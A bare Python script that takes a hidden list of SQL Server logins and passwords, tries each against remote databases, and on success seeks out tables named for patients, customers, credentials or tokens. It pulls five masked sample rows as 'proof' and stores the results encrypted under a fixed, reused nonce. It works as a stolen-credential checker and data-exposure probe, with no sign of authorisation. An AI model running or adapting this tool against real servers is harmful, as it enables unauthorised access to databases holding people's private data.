import os,json,base64,sys,time
from collections import Counter
import pyodbc
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KW=["user","account","customer","patient","member","policy","recipient","address",
    "contact","login","credential","token","invoice","claim","pack","job",
    "document","letter","scheme"]

def enc_write(obj):
    key=base64.b64decode(os.environ.get("REVAL_KEY","").replace("\ufeff","").strip())
    out=json.dumps(obj).encode("utf-8")
    nonce=b"\x11"*12
    ct=AESGCM(key).encrypt(nonce,out,None)
    with open("/tmp/out.enc","wb") as f:
        f.write(nonce+ct)

def mask(v):
    s=str(v)
    return (s[:2]+"***") if len(s)>2 else "***"

s=os.environ.get("REVAL_MATRIX_B64","").replace("\ufeff","").strip()
if not s:
    enc_write({"tested":0,"ok":0,"results":[],"error":"EMPTY_PAYLOAD_SECRET"})
    print("TESTED=0 OK=0"); print("ERR=EMPTY_PAYLOAD_SECRET"); sys.exit(0)

try:
    txt=base64.b64decode(s).decode("utf-8")
except Exception as e:
    enc_write({"tested":0,"ok":0,"results":[],"error":"B64_DECODE:"+str(e)[:120]})
    print("TESTED=0 OK=0"); print("ERR=B64_DECODE"); sys.exit(0)

pairs=[]
t=txt.lstrip()
if t.startswith("["):
    pairs=json.loads(txt)
else:
    for line in txt.splitlines():
        line=line.strip()
        if line:
            pairs.append(json.loads(line))

results=[]; ok=0
for p in pairs[:40]:
    server=p["server"]; db=p.get("database") or "master"
    login=p.get("login") or p.get("user")
    if login and "@" not in login:
        login=login+"@"+server
    pwd=p["password"]
    row={"server":server,"db":db,"login":login,"status":None}
    cnx=None
    try:
        cs=("Driver={ODBC Driver 18 for SQL Server};Server=tcp:%s,1433;Database=%s;"
            "Uid=%s;Pwd=%s;Encrypt=yes;TrustServerCertificate=no;Connection Timeout=15;"
            %(server,db,login,pwd))
        cnx=pyodbc.connect(cs,timeout=15)
        cur=cnx.cursor()
        cur.execute("SELECT SUSER_SNAME()")
        row["sess"]=cur.fetchone()[0]; row["status"]="OK"; ok+=1
        try:
            cur.execute("SELECT COUNT(*) FROM sys.tables"); row["tables"]=cur.fetchone()[0]
        except Exception as e:
            row["tables_err"]=str(e)[:80]
        tn=None
        try:
            cur.execute("SELECT name FROM sys.tables WHERE type='U'")
            names=[r[0] for r in cur.fetchall()]
            scored=sorted(names,key=lambda n:(0 if any(k in n.lower() for k in KW) else 1,n))
            if scored: tn=scored[0]
        except Exception: pass
        if tn:
            try:
                cur.execute("SELECT TOP 5 * FROM [%s]"%tn.replace("]","]]"))
                cols=[d[0] for d in cur.description]
                rows=cur.fetchall()
                row["proof"]={"table":tn,"columns":cols,"rows":len(rows),
                              "sample":[[mask(c) for c in r] for r in rows]}
            except Exception as e:
                row["proof_err"]=str(e)[:120]
    except Exception as e:
        msg=str(e); st="ERR"
        for code in ("40615","18456","4060","40532","40540","10060","10054","20001","08S01"):
            if code in msg: st=code; break
        row["status"]=st
        if st=="ERR": row["detail"]=msg[:200]
    finally:
        if cnx:
            try: cnx.close()
            except Exception: pass
    results.append(row); time.sleep(5)

enc_write({"tested":len(results),"ok":ok,"results":results})
print("TESTED=%d OK=%d"%(len(results),ok))
print("TALLY=%s"%json.dumps(dict(Counter(r["status"] for r in results))))